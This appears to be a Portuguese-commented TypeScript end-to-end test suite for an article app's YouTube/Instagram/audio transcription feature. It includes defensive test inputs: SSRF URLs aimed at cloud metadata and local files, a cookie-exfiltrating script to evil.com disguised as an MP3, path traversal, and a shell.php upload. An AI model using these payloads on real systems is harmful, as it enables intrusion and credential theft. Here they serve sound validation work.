/**
 * Suite de Testes E2E — Phase 42 (Tasks 309-313)
 * Valida:
 * - Cenário 1: Parser & SSRF Guard de URLs YouTube / Instagram
 * - Cenário 2: Validação binária de Magic Bytes de Áudio (MP3, M4A, OGG, WAV, WebM)
 * - Cenário 3: Extratores YouTube/Instagram & Contrato da Rota /api/articles/transcribe
 * - Cenário 4: Integração Transcrição -> Matéria nos 4 níveis + Sanitize HTML
 * - Cenário 5: Responsividade Mobile-First, Headers CSP/Permissions-Policy & Auditoria Estática
 */

import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";

import {
  parseMediaUrlSync,
  parseAndValidateMediaUrl,
} from "@/lib/media/url-parser";
import { extractYouTubeContent } from "@/lib/media/youtube-extractor";
import { extractInstagramContent } from "@/lib/media/instagram-extractor";
import {
  detectAudioFormatFromMagicBytes,
  validateAudioBuffer,
  transcribeYouTubeUrlWithGemini,
  MAX_AUDIO_UPLOAD_BYTES,
} from "@/lib/ai/transcription";
import { formatRawTextToHtmlParagraphs } from "@/app/api/articles/manual/route";
import {
  buildManualArticlePrompts,
  type CompletionLevel,
  type SummaryLength,
} from "@/lib/ai/manual-prompts";
import { splitTranscriptSemantically } from "@/lib/ai/chunking";
import { generateLongArticleWithMapReduce } from "@/lib/ai/long-content-pipeline";
import type { AIProvider } from "@/lib/ai/types";
import { formatAiProviderErrorForUser } from "@/lib/ai/error-formatter";
import { sanitizeHtml } from "@/lib/security/sanitize-html";
import { ResolverError, SSRFSecurityError } from "@/lib/affiliate/ssrf";

const PROJECT_ROOT = process.cwd();

function makeBufferWithPrefix(prefix: number[], totalLength = 256): Buffer {
  const buf = Buffer.alloc(totalLength, 0x00);
  for (let i = 0; i < prefix.length; i++) {
    buf[i] = prefix[i];
  }
  return buf;
}

async function runScenario1UrlParserAndSsrf() {
  console.log("\n[Cenário 1] Parser & Anti-SSRF para YouTube e Instagram...");

  // 1A. YouTube formats
  const ytCases: Array<[string, string]> = [
    ["https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s", "dQw4w9WgXcQ"],
    ["https://youtu.be/dQw4w9WgXcQ?si=abc123", "dQw4w9WgXcQ"],
    ["https://www.youtube.com/shorts/AbCdEf12345", "AbCdEf12345"],
    ["https://www.youtube.com/live/XyZ_9876543?feature=share", "XyZ_9876543"],
    ["https://m.youtube.com/watch?v=M7lc1UVf-VE", "M7lc1UVf-VE"],
    ["https://www.youtube.com/embed/dQw4w9WgXcQ", "dQw4w9WgXcQ"],
  ];

  for (const [rawUrl, expectedId] of ytCases) {
    const parsed = parseMediaUrlSync(rawUrl);
    assert.equal(parsed.platform, "YOUTUBE");
    assert.equal(parsed.id, expectedId);
    assert.equal(
      parsed.canonicalUrl,
      `https://www.youtube.com/watch?v=${expectedId}`
    );
  }

  // 1B. Instagram formats
  const igCases: Array<[string, string]> = [
    ["https://www.instagram.com/reel/CxYzAb12345/?igsh=test", "CxYzAb12345"],
    ["https://instagram.com/reels/DR998877_aB/", "DR998877_aB"],
    ["https://www.instagram.com/p/C9988776655/", "C9988776655"],
    ["https://www.instagram.com/tv/B1234567890/", "B1234567890"],
  ];

  for (const [rawUrl, expectedShortcode] of igCases) {
    const parsed = parseMediaUrlSync(rawUrl);
    assert.equal(parsed.platform, "INSTAGRAM");
    assert.equal(parsed.id, expectedShortcode);
    assert.equal(
      parsed.canonicalUrl,
      `https://www.instagram.com/p/${expectedShortcode}/`
    );
  }

  // 1C. Blocked SSRF & unauthorized domains/schemes
  const maliciousUrls = [
    "http://127.0.0.1/watch?v=dQw4w9WgXcQ",
    "http://localhost:3000/reel/AbCdEf12345/",
    "http://169.254.169.254/latest/meta-data/",
    "http://192.168.1.1/admin",
    "https://evil.com/watch?v=dQw4w9WgXcQ",
    "https://youtube.com.evil.com/watch?v=dQw4w9WgXcQ",
    "file:///etc/passwd",
    "javascript:alert(1)",
    "https://user:secret@www.youtube.com/watch?v=dQw4w9WgXcQ",
  ];

  for (const badUrl of maliciousUrls) {
    await assert.rejects(
      async () => {
        await parseAndValidateMediaUrl(badUrl);
      },
      (err: unknown) => err instanceof SSRFSecurityError,
      `Expected SSRFSecurityError for blocked URL: ${badUrl}`
    );
  }

  for (const malformedUrl of ["", "not-a-url", "https://www.youtube.com/watch?v=short"]) {
    await assert.rejects(
      async () => {
        await parseAndValidateMediaUrl(malformedUrl);
      },
      (err: unknown) => err instanceof ResolverError,
      `Expected ResolverError for malformed URL: ${malformedUrl}`
    );
  }

  console.log("  -> Cenário 1 PASS (6 YouTube, 4 Instagram, 9 SSRF bloqueios, 3 URLs inválidas).");
}

async function runScenario2AudioMagicBytes() {
  console.log("\n[Cenário 2] Validação binária de Magic Bytes de Áudio...");

  // Legitimate formats
  const mp3Id3 = makeBufferWithPrefix([0x49, 0x44, 0x33, 0x04, 0x00]); // "ID3"
  const resMp3Id3 = validateAudioBuffer(mp3Id3, {
    filename: "../../etc/entrevista-coletiva.mp3",
    declaredMimeType: "audio/mpeg",
  });
  assert.equal(resMp3Id3.format, "mp3");
  assert.equal(resMp3Id3.mimeType, "audio/mpeg");
  assert.ok(!resMp3Id3.safeFilename.includes(".."));
  assert.ok(resMp3Id3.safeFilename.endsWith(".mp3"));

  const mp3Sync = makeBufferWithPrefix([0xff, 0xfb, 0x90, 0x64]); // MPEG frame sync
  const resMp3Sync = detectAudioFormatFromMagicBytes(mp3Sync);
  assert.equal(resMp3Sync?.format, "mp3");

  const m4aBuf = makeBufferWithPrefix([
    0x00, 0x00, 0x00, 0x20, 0x66, 0x74, 0x79, 0x70, 0x4d, 0x34, 0x41, 0x20,
  ]); // ...ftypM4A
  const resM4a = validateAudioBuffer(m4aBuf, {
    filename: "nota-voz.m4a",
    declaredMimeType: "audio/mp4",
  });
  assert.equal(resM4a.format, "mp4");
  assert.equal(resM4a.extension, "m4a");

  const oggBuf = makeBufferWithPrefix([0x4f, 0x67, 0x67, 0x53, 0x00, 0x02]); // "OggS"
  const resOgg = validateAudioBuffer(oggBuf, {
    filename: "whatsapp-audio.ogg",
    declaredMimeType: "audio/ogg; codecs=opus",
  });
  assert.equal(resOgg.format, "ogg");

  const wavBuf = makeBufferWithPrefix([
    0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00, 0x57, 0x41, 0x56, 0x45,
  ]); // RIFF....WAVE
  const resWav = validateAudioBuffer(wavBuf, {
    filename: "estudio.wav",
    declaredMimeType: "audio/wav",
  });
  assert.equal(resWav.format, "wav");

  const webmBuf = makeBufferWithPrefix([0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42]); // EBML WebM
  const resWebm = validateAudioBuffer(webmBuf, {
    filename: "gravacao.webm",
    declaredMimeType: "audio/webm",
  });
  assert.equal(resWebm.format, "webm");

  // Fake / malicious files renamed to .mp3
  const xssDisguisedAsMp3 = Buffer.from(
    "<script>fetch('https://evil.com?c='+document.cookie)</script>".repeat(5),
    "utf8"
  );
  assert.throws(
    () =>
      validateAudioBuffer(xssDisguisedAsMp3, {
        filename: "malicious.mp3",
        declaredMimeType: "audio/mpeg",
      }),
    /assinatura binária/i
  );

  const peExeDisguisedAsMp3 = makeBufferWithPrefix([0x4d, 0x5a, 0x90, 0x00]); // "MZ" PE binary
  assert.throws(
    () =>
      validateAudioBuffer(peExeDisguisedAsMp3, {
        filename: "payload.mp3",
        declaredMimeType: "audio/mpeg",
      }),
    /assinatura binária/i
  );

  // Forbidden extension even with valid bytes
  assert.throws(
    () =>
      validateAudioBuffer(mp3Id3, {
        filename: "shell.php",
        declaredMimeType: "audio/mpeg",
      }),
    /Extensão de arquivo não permitida/i
  );

  // Empty & oversized check
  assert.throws(() => validateAudioBuffer(Buffer.alloc(0)), /vazio/i);
  assert.throws(
    () =>
      validateAudioBuffer(
        makeBufferWithPrefix([0x49, 0x44, 0x33], MAX_AUDIO_UPLOAD_BYTES + 1)
      ),
    /25 MB/i
  );

  console.log(
    "  -> Cenário 2 PASS (MP3 ID3/Sync, M4A, OGG, WAV, WebM aceitos; XSS/EXE/extensão/oversize rejeitados)."
  );
}

async function runScenario3ExtractorsAndRouteContract() {
  console.log(
    "\n[Cenário 3] Extratores YouTube/Instagram & Contrato da Rota /api/articles/transcribe..."
  );

  const originalFetch = globalThis.fetch;

  try {
    // Mock YouTube oEmbed + Innertube + TimedText JSON3
    globalThis.fetch = async (input: RequestInfo | URL): Promise<Response> => {
      const url = typeof input === "string" ? input : input.toString();

      if (url.includes("youtube.com/oembed")) {
        return new Response(
          JSON.stringify({
            title: "Entrevista Coletiva de Tecnologia 2026",
            author_name: "Canal Tech Brasil",
            thumbnail_url: "https://i.ytimg.com/vi/dQw4w9WgXcQ/hqdefault.jpg",
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }

      if (url.includes("youtubei/v1/player")) {
        return new Response(
          JSON.stringify({
            videoDetails: {
              title: "Entrevista Coletiva de Tecnologia 2026",
              author: "Canal Tech Brasil",
              shortDescription: "Resumo oficial da coletiva de imprensa.",
            },
            captions: {
              playerCaptionsTracklistRenderer: {
                captionTracks: [
                  {
                    baseUrl: "https://www.youtube.com/api/timedtext?v=dQw4w9WgXcQ&lang=pt",
                    languageCode: "pt",
                    kind: "standard",
                  },
                ],
              },
            },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }

      if (url.includes("api/timedtext")) {
        return new Response(
          JSON.stringify({
            events: [
              { segs: [{ utf8: "Olá a todos, bem-vindos à coletiva." }] },
              {
                segs: [
                  { utf8: "Hoje anunciamos a nova plataforma aberta para jornalistas." },
                ],
              },
            ],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }

      if (url.includes("instagram.com/p/CxYzAb12345/embed/captioned/")) {
        const html = `
          <html>
            <head>
              <meta property="og:image" content="https://scontent.cdninstagram.com/v/thumb.jpg" />
            </head>
            <body>
              <span class="UsernameText">jornalista.oficial</span>
              <div class="Caption">
                <a class="CaptionUsername">jornalista.oficial</a>
                Bastidores exclusivos da inauguração do novo centro de pesquisa em São Paulo. Confira os principais pontos anunciados durante o evento desta manhã.
              </div>
            </body>
          </html>
        `;
        return new Response(html, {
          status: 200,
          headers: { "Content-Type": "text/html" },
        });
      }

      return new Response("Not Found", { status: 404 });
    };

    const ytParsed = parseMediaUrlSync(
      "https://www.youtube.com/watch?v=dQw4w9WgXcQ"
    );
    const ytResult = await extractYouTubeContent(ytParsed);
    assert.equal(ytResult.extractionMethod, "YOUTUBE_CAPTIONS");
    assert.equal(ytResult.title, "Entrevista Coletiva de Tecnologia 2026");
    assert.equal(ytResult.author, "Canal Tech Brasil");
    assert.ok(
      ytResult.transcript?.includes("nova plataforma aberta para jornalistas")
    );

    const igParsed = parseMediaUrlSync(
      "https://www.instagram.com/reel/CxYzAb12345/"
    );
    const igResult = await extractInstagramContent(igParsed);
    assert.equal(igResult.extractionMethod, "INSTAGRAM_EMBED_CAPTION");
    assert.equal(igResult.author, "@jornalista.oficial");
    assert.ok(igResult.caption?.includes("novo centro de pesquisa em São Paulo"));
  } finally {
    globalThis.fetch = originalFetch;
  }

  // Static contract checks for /api/articles/transcribe & manual/route.ts
  const transcribeRouteSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/api/articles/transcribe/route.ts"),
    "utf8"
  );
  assert.ok(
    transcribeRouteSource.includes("getSessionWorkspaceId"),
    "transcribe route must verify workspace session"
  );
  assert.ok(
    transcribeRouteSource.includes("checkRateLimit"),
    "transcribe route must enforce rate limiting"
  );
  assert.ok(
    transcribeRouteSource.includes('"X-Content-Type-Options": "nosniff"'),
    "transcribe route must set X-Content-Type-Options: nosniff"
  );
  assert.ok(
    transcribeRouteSource.includes("tryConvertRemoteThumbnailToDataUri"),
    "transcribe route must convert Instagram thumbnails into Data URIs to bypass CORP restrictions"
  );
  assert.ok(
    transcribeRouteSource.includes("export const maxDuration = 300"),
    "transcribe route must export maxDuration = 300"
  );
  assert.ok(
    transcribeRouteSource.includes("TODO(security)"),
    "transcribe route must include AV scan TODO(security) comment per policy"
  );

  // Mocked Gemini YouTube URL fallback checks (MEDIA_RESOLUTION_LOW, video/mp4, 400 retry, 429 error propagation)
  const originalEnvGemini = process.env.GEMINI_API_KEY;
  process.env.GEMINI_API_KEY = "AIzaTestMockKeyForPhase42Suite";
  try {
    const capturedBodies: Array<Record<string, unknown>> = [];
    let callIdx = 0;

    globalThis.fetch = async (
      _input: RequestInfo | URL,
      init?: RequestInit
    ): Promise<Response> => {
      callIdx++;
      if (typeof init?.body === "string") {
        capturedBodies.push(JSON.parse(init.body) as Record<string, unknown>);
      }
      if (callIdx === 1) {
        return new Response(
          JSON.stringify({
            error: { message: "Unknown name 'mediaResolution' in generationConfig" },
          }),
          { status: 400, headers: { "Content-Type": "application/json" } }
        );
      }
      if (callIdx === 2) {
        return new Response(
          JSON.stringify({
            candidates: [
              {
                content: {
                  parts: [{ text: "Transcrição simulada com sucesso após retry." }],
                },
              },
            ],
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      return new Response(
        JSON.stringify({
          error: { message: "Quota exceeded for TPM limit" },
        }),
        { status: 429, headers: { "Content-Type": "application/json" } }
      );
    };

    const retryOk = await transcribeYouTubeUrlWithGemini(
      "https://www.youtube.com/watch?v=lNvItiomUSE",
      "test-e2e-nonexistent-workspace"
    );
    assert.equal(retryOk.status, "ok");
    assert.equal(
      retryOk.transcript,
      "Transcrição simulada com sucesso após retry."
    );
    assert.equal(capturedBodies.length, 2);

    const firstGenConfig = capturedBodies[0].generationConfig as Record<
      string,
      unknown
    >;
    assert.equal(firstGenConfig.mediaResolution, "MEDIA_RESOLUTION_LOW");
    const firstContents = capturedBodies[0].contents as Array<{
      parts: Array<{ fileData?: { mimeType?: string; fileUri?: string } }>;
    }>;
    assert.equal(firstContents[0].parts[0].fileData?.mimeType, "video/mp4");
    assert.equal(capturedBodies[1].generationConfig, undefined);

    const quotaErr = await transcribeYouTubeUrlWithGemini(
      "https://www.youtube.com/watch?v=lNvItiomUSE",
      "test-e2e-nonexistent-workspace"
    );
    assert.equal(quotaErr.status, "error");
    assert.equal(quotaErr.httpStatus, 429);
    assert.ok(
      quotaErr.errorMessage?.includes("Quota exceeded for TPM limit"),
      "429 error must surface diagnostic errorMessage instead of returning null"
    );
  } finally {
    globalThis.fetch = originalFetch;
    if (originalEnvGemini === undefined) {
      delete process.env.GEMINI_API_KEY;
    } else {
      process.env.GEMINI_API_KEY = originalEnvGemini;
    }
  }

  const transcriptionLibSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/lib/ai/transcription.ts"),
    "utf8"
  );
  assert.ok(
    transcriptionLibSource.includes('"x-goog-api-key"'),
    "Gemini requests must pass API key via header x-goog-api-key, never URL query string"
  );
  assert.ok(
    !transcriptionLibSource.includes("?key="),
    "API keys must never appear in URL query string (?key=)"
  );

  console.log("  -> Cenário 3 PASS (Extratores e contratos de segurança verificados).");
}

async function runScenario4TranscriptToArticle4Levels() {
  console.log(
    "\n[Cenário 4] Transcrição -> Matéria nos 4 Níveis + Sanitização XSS..."
  );

  const sampleTranscript =
    "Prefeitura confirma ampliação do corredor de ônibus na zona sul.\n\nA previsão de entrega das novas estações é para o segundo semestre, com investimento de R$ 45 milhões.<script>alert('xss')</script>";

  // 1. Test FORMAT_ONLY HTML builder + sanitizer
  const formattedHtml = formatRawTextToHtmlParagraphs(sampleTranscript);
  const sanitized = sanitizeHtml(formattedHtml);
  assert.ok(!sanitized.includes("<script>"), "XSS script tag must be stripped");
  assert.ok(
    sanitized.includes("<p>Prefeitura confirma ampliação do corredor de ônibus na zona sul.</p>"),
    "Clean paragraphs must remain intact"
  );

  // 2. Test all 5 completion levels + 3 Summary lengths in prompt generator
  const levels: CompletionLevel[] = [
    "FORMAT_ONLY",
    "LIGHT",
    "MEDIUM",
    "LARGE",
    "SUMMARY",
  ];
  const categories = [
    { id: "cat-1", name: "Cidades", slug: "cidades" },
    { id: "cat-2", name: "Mobilidade", slug: "mobilidade" },
  ];

  for (const level of levels) {
    const summaryLengths: SummaryLength[] =
      level === "SUMMARY" ? ["SHORT", "MEDIUM", "LONG"] : ["MEDIUM"];
    for (const sLen of summaryLengths) {
      const prompts = buildManualArticlePrompts({
        level,
        summaryLength: sLen,
        titleHint: "Ampliação do corredor de ônibus",
        rawText: sampleTranscript,
        categories,
      });
      assert.ok(prompts.systemPrompt.length > 50);
      assert.ok(prompts.userPrompt.includes("Ampliação do corredor de ônibus"));
      assert.ok(prompts.userPrompt.includes("R$ 45 milhões"));
      if (level === "SUMMARY") {
        assert.ok(
          prompts.systemPrompt.includes("RESUMO") &&
            prompts.systemPrompt.includes("palavras")
        );
      }
    }
  }

  // 3. Test Semantic Chunking + Overlap on long transcript with timestamps
  const longInterviewParts: string[] = [];
  for (let i = 0; i < 45; i++) {
    const mins = String(i * 2).padStart(2, "0");
    longInterviewParts.push(
      `[00:${mins}:00] Entrevistado: No bloco ${i + 1} da entrevista, discutimos o impacto econômico de R$ ${10 + i} milhões na infraestrutura regional, com previsão de entrega em 2027 e geração de ${100 + i * 5} empregos diretos.\n\nO especialista ressaltou ainda que a integração logística depende da revisão regulatória prevista para o próximo semestre.`
    );
  }
  const longTranscript = longInterviewParts.join("\n\n");
  const chunks = splitTranscriptSemantically(longTranscript, {
    targetTokens: 500,
    maxTokens: 700,
    overlapTokens: 60,
  });
  assert.ok(chunks.length >= 3, "Long transcript must produce multiple chunks");
  assert.ok(chunks[0].startTime === "00:00:00", "First chunk preserves timestamp");
  assert.ok(chunks[0].tokenCount > 0);

  // 4. Test Map-Reduce + Hierarchical Reduce + Planning + Drafting + Coverage Validation
  let callCount = 0;
  const mockProvider: AIProvider = {
    name: "MockLongProvider",
    model: "mock-model",
    async generateArticle() {
      throw new Error("Should call completePrompt");
    },
    async completePrompt(systemPrompt: string) {
      callCount++;
      if (systemPrompt.includes("segmento")) {
        return JSON.stringify({
          mainTopic: "Infraestrutura Regional",
          chronologySummary: "Anúncio de investimentos",
          units: [
            {
              id: `c${callCount}-u1`,
              topic: "Investimentos",
              details: "Previsão de entrega em 2027",
              factsAndNumbers: ["R$ 10 milhões"],
              examples: [],
              opinionsAndQualifications: ["Depende de revisão regulatória"],
            },
          ],
        });
      }
      if (systemPrompt.includes("consolidação editorial")) {
        return JSON.stringify({
          centralThemes: ["Infraestrutura"],
          contentUnits: [
            {
              id: "u-final-1",
              topic: "Infraestrutura",
              details: "Investimentos previstos até 2027",
              factsAndNumbers: ["R$ 10 milhões"],
              examples: [],
              opinionsAndQualifications: [],
              sourceRef: "00:00:00",
            },
          ],
          factsAndNumbers: ["R$ 10 milhões", "2027"],
          opinionsAndQualifications: [],
          chronology: ["2027"],
        });
      }
      if (systemPrompt.includes("planejando a estrutura")) {
        return JSON.stringify({
          centralTheme: "Investimentos em Infraestrutura",
          editorialAngle: "Análise resumida",
          provisionalTitle: "Entrevista destaca plano de infraestrutura para 2027",
          sections: [
            {
              heading: "Principais pontos econômicos",
              focus: "Impacto de R$ 10 milhões",
              unitIds: ["u-final-1"],
            },
          ],
          conclusionFocus: "Próximos passos regulatórios",
        });
      }
      if (systemPrompt.includes("verificando cobertura")) {
        return JSON.stringify({
          coverageStatus: "COMPLETE",
          criticalOmissions: [],
          unsupportedClaims: [],
          factualIssues: [],
          recommendedCorrections: [],
        });
      }
      return JSON.stringify({
        relevant: true,
        score: 9.8,
        title: "Entrevista destaca plano de infraestrutura para 2027",
        summary: "Resumo dos principais pontos abordados na entrevista.",
        content:
          "<p>A entrevista abordou o plano de infraestrutura para 2027.</p><h2>Impacto Econômico</h2><p>O investimento previsto é de <strong>R$ 10 milhões</strong>.</p>",
        suggestedCategoryId: "cat-1",
        tags: ["Infraestrutura", "Economia", "2027"],
        seoFocusKeyword: "infraestrutura",
        seoTitle: "Plano de infraestrutura para 2027",
        seoDescription: "Confira os principais pontos da entrevista sobre infraestrutura.",
      });
    },
    async testConnection() {
      return { connected: true, provider: "mock", model: "mock" };
    },
  };

  const mapReduceResult = await generateLongArticleWithMapReduce({
    provider: mockProvider,
    input: {
      originalTitle: "Entrevista Completa",
      originalContent: longTranscript,
      categories,
      completionLevel: "SUMMARY",
      summaryLength: "MEDIUM",
    },
  });
  assert.ok(mapReduceResult.chunksProcessed >= 2);
  assert.equal(mapReduceResult.coverageStatus, "COMPLETE");
  assert.ok(mapReduceResult.article.content.includes("<h2>Impacto Econômico</h2>"));

  // 5. Test AI provider error translation & safety masking
  const inFlight402 = formatAiProviderErrorForUser(
    new Error(
      'Erro na API OpenAI-Compatible (402): {"error":{"message":"This request would exceed your available credits given your current in-flight requests. Retry after in-flight requests settle, or add credits.","code":402}}'
    )
  );
  assert.equal(inFlight402?.statusCode, 402);
  assert.ok(
    inFlight402?.message.includes("créditos") &&
      inFlight402?.message.includes("em andamento"),
    "OpenRouter 402 in-flight error must return clear Portuguese message"
  );

  const regular402 = formatAiProviderErrorForUser(
    new Error("Erro na API OpenAI-Compatible (402): Insufficient credits")
  );
  assert.equal(regular402?.statusCode, 402);
  assert.ok(regular402?.message.includes("Créditos insuficientes"));

  const rate429 = formatAiProviderErrorForUser(
    new Error("Erro na API OpenAI-Compatible (429): Too many requests")
  );
  assert.equal(rate429?.statusCode, 429);

  const auth401 = formatAiProviderErrorForUser(
    new Error("Erro na API OpenAI (401): Incorrect API key provided")
  );
  assert.equal(auth401?.statusCode, 401);

  const prismaInternal = formatAiProviderErrorForUser(
    new Error("PrismaClientKnownRequestError: relation does not exist")
  );
  assert.equal(
    prismaInternal,
    null,
    "Internal Prisma/DB errors must return null so handleApiError masks them"
  );

  const pollinationsRawLimit = formatAiProviderErrorForUser(
    new Error(
      'Erro ao gerar imagem na Pollinations.ai (HTTP 402): {"status":402,"success":false,"error":{"code":"FREE_LIMIT","message":"Free limit reached: 1 image every 45 seconds per IP. Retry after 14s, or get unlimited images with a Pollinations API key"}}'
    )
  );
  assert.equal(pollinationsRawLimit?.statusCode, 429);
  assert.ok(
    pollinationsRawLimit?.message.includes("sem limite") &&
      pollinationsRawLimit?.message.includes("14s"),
    "Pollinations FREE_LIMIT error must surface sem limite message with retry seconds"
  );

  const pollinationsFormattedMsg =
    "Limite gratuito de geração de imagens da Pollinations.ai atingido (sem limite disponível no momento). Aguarde 14s e tente novamente, ou configure outro provedor de imagens em Configurações > Inteligência Artificial > Imagens.";
  const pollinationsPassThrough = formatAiProviderErrorForUser(
    new Error(pollinationsFormattedMsg)
  );
  assert.equal(pollinationsPassThrough?.statusCode, 429);
  assert.equal(pollinationsPassThrough?.message, pollinationsFormattedMsg);

  console.log(
    "  -> Cenário 4 PASS (5 modos + Resumo Curto/Médio/Longo, Semantic Chunking, Map-Reduce, formatAiProviderErrorForUser e sanitizeHtml validados)."
  );
}

async function runScenario5MobileFirstAndSecurityAudit() {
  console.log(
    "\n[Cenário 5] Responsividade Mobile-First, CSP/Permissions-Policy & Segurança Frontend..."
  );

  const pageSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/(app)/publishing/manual/page.tsx"),
    "utf8"
  );
  assert.ok(
    pageSource.includes("pt-16") && pageSource.includes("pb-28"),
    "Manual page must reserve mobile top/bottom spacing for fixed hamburger button and sticky bar"
  );

  const creatorSource = fs.readFileSync(
    path.join(
      PROJECT_ROOT,
      "src/components/publishing/manual-article-creator.tsx"
    ),
    "utf8"
  );
  assert.ok(
    creatorSource.includes("Texto / Pauta") &&
      creatorSource.includes("YouTube / Instagram") &&
      creatorSource.includes("Áudio MP3 / Voz"),
    "UI must provide all 3 multimedia source tabs"
  );
  assert.ok(
    creatorSource.includes("grid-cols-2 md:grid-cols-3 lg:grid-cols-5") &&
      creatorSource.includes("Tamanho do Resumo Formatado"),
    "Completion levels must include 5 modes (2-col mobile grid) and SUMMARY length selector"
  );
  const titleIdx = creatorSource.indexOf("Título ou Ideia de Título (Opcional)");
  const siteIdx = creatorSource.indexOf("Site WordPress Destino");
  const catIdx = creatorSource.indexOf("Categoria no WordPress (Opcional)");
  const tabsIdx = creatorSource.indexOf('role="tablist"');
  assert.ok(
    titleIdx > 0 && siteIdx > titleIdx && catIdx > siteIdx && tabsIdx > catIdx,
    "Title, WordPress Site, and Category must appear BEFORE the content source tabs (Text/YouTube/Audio)"
  );
  assert.ok(
    creatorSource.includes("sticky bottom-3") &&
      creatorSource.includes("lg:static"),
    "UI must expose a mobile-first sticky bottom action bar that becomes static on desktop"
  );
  assert.ok(
    creatorSource.includes("MediaRecorder"),
    "UI must integrate browser MediaRecorder API for voice capture"
  );
  assert.ok(
    !creatorSource.includes("window.alert(") &&
      !creatorSource.includes("window.confirm(") &&
      !/\balert\(/.test(creatorSource),
    "UI must not call blocking native alert() dialogs"
  );
  assert.ok(
    !creatorSource.includes("dangerouslySetInnerHTML"),
    "UI must avoid dangerouslySetInnerHTML"
  );

  const nextConfigSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "next.config.ts"),
    "utf8"
  );
  assert.ok(
    nextConfigSource.includes("microphone=(self)"),
    "Permissions-Policy must allow microphone=(self) for voice recording"
  );
  assert.ok(
    nextConfigSource.includes("media-src 'self' blob: data:"),
    "CSP must include media-src 'self' blob: data: for local audio playback"
  );
  assert.ok(
    nextConfigSource.includes("camera=()"),
    "Permissions-Policy must keep camera=() locked down"
  );
  assert.ok(
    nextConfigSource.includes("frame-ancestors 'none'"),
    "CSP must preserve frame-ancestors 'none'"
  );

  // Check dedicated Audio & Video Settings tab + endpoints + AES encryption
  const aiSettingsPageSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/(app)/settings/ai/page.tsx"),
    "utf8"
  );
  assert.ok(
    aiSettingsPageSource.includes("Áudio & Vídeo (Transcrição)") &&
      aiSettingsPageSource.includes("inheritAudioKeyCheckbox"),
    "Settings AI page must expose Áudio & Vídeo tab with inherit-main-key checkbox"
  );
  const transcriptionConfigRouteSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/api/ai/transcription/config/route.ts"),
    "utf8"
  );
  assert.ok(
    transcriptionConfigRouteSource.includes("getSessionWorkspaceId") &&
      transcriptionConfigRouteSource.includes("encrypt("),
    "Audio/Video config API must enforce workspace session and AES-256-GCM encryption"
  );

  // Check Billing Feature Permissions gating on Manual Creation, Media Links & Audio MP3
  const manualRouteSource = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/api/articles/manual/route.ts"),
    "utf8"
  );
  const transcribeRouteCheck = fs.readFileSync(
    path.join(PROJECT_ROOT, "src/app/api/articles/transcribe/route.ts"),
    "utf8"
  );
  assert.ok(
    manualRouteSource.includes("PUBLISHING_FEATURES.MANUAL_CREATION"),
    "POST /api/articles/manual must enforce PUBLISHING_FEATURES.MANUAL_CREATION"
  );
  assert.ok(
    transcribeRouteCheck.includes("PUBLISHING_FEATURES.MANUAL_CREATION") &&
      transcribeRouteCheck.includes("PUBLISHING_FEATURES.MEDIA_LINK_TRANSCRIPTION") &&
      transcribeRouteCheck.includes("PUBLISHING_FEATURES.AUDIO_TRANSCRIPTION"),
    "POST /api/articles/transcribe must enforce MANUAL_CREATION, MEDIA_LINK_TRANSCRIPTION and AUDIO_TRANSCRIPTION"
  );
  assert.ok(
    creatorSource.includes("allowMediaLinks") &&
      creatorSource.includes("allowAudioUpload"),
    "ManualArticleCreator must respect plan entitlements allowMediaLinks and allowAudioUpload"
  );

  // Check zero shell execution across all new Phase 42 files
  const phase42Files = [
    "src/lib/media/url-parser.ts",
    "src/lib/media/youtube-extractor.ts",
    "src/lib/media/instagram-extractor.ts",
    "src/lib/ai/transcription.ts",
    "src/app/api/articles/transcribe/route.ts",
    "src/app/api/articles/manual/route.ts",
  ];
  for (const relPath of phase42Files) {
    const content = fs.readFileSync(path.join(PROJECT_ROOT, relPath), "utf8");
    assert.ok(
      !content.includes("child_process") &&
        !content.includes("execSync") &&
        !content.includes("spawn("),
      `${relPath} must never import or invoke shell child_process`
    );
  }

  console.log(
    "  -> Cenário 5 PASS (Mobile-first UI, CSP/Permissions-Policy e zero child_process verificados)."
  );
}

async function main() {
  console.log("==============================================");
  console.log("  Phase 42 E2E Suite — Transcrição & Mobile UI ");
  console.log("==============================================");

  await runScenario1UrlParserAndSsrf();
  await runScenario2AudioMagicBytes();
  await runScenario3ExtractorsAndRouteContract();
  await runScenario4TranscriptToArticle4Levels();
  await runScenario5MobileFirstAndSecurityAudit();

  console.log("\n✅ TODOS OS 5 CENÁRIOS DA PHASE 42 PASSARAM COM SUCESSO!");
}

main().catch((err) => {
  console.error("\n❌ FALHA NA SUÍTE E2E DA PHASE 42:", err);
  process.exit(1);
});
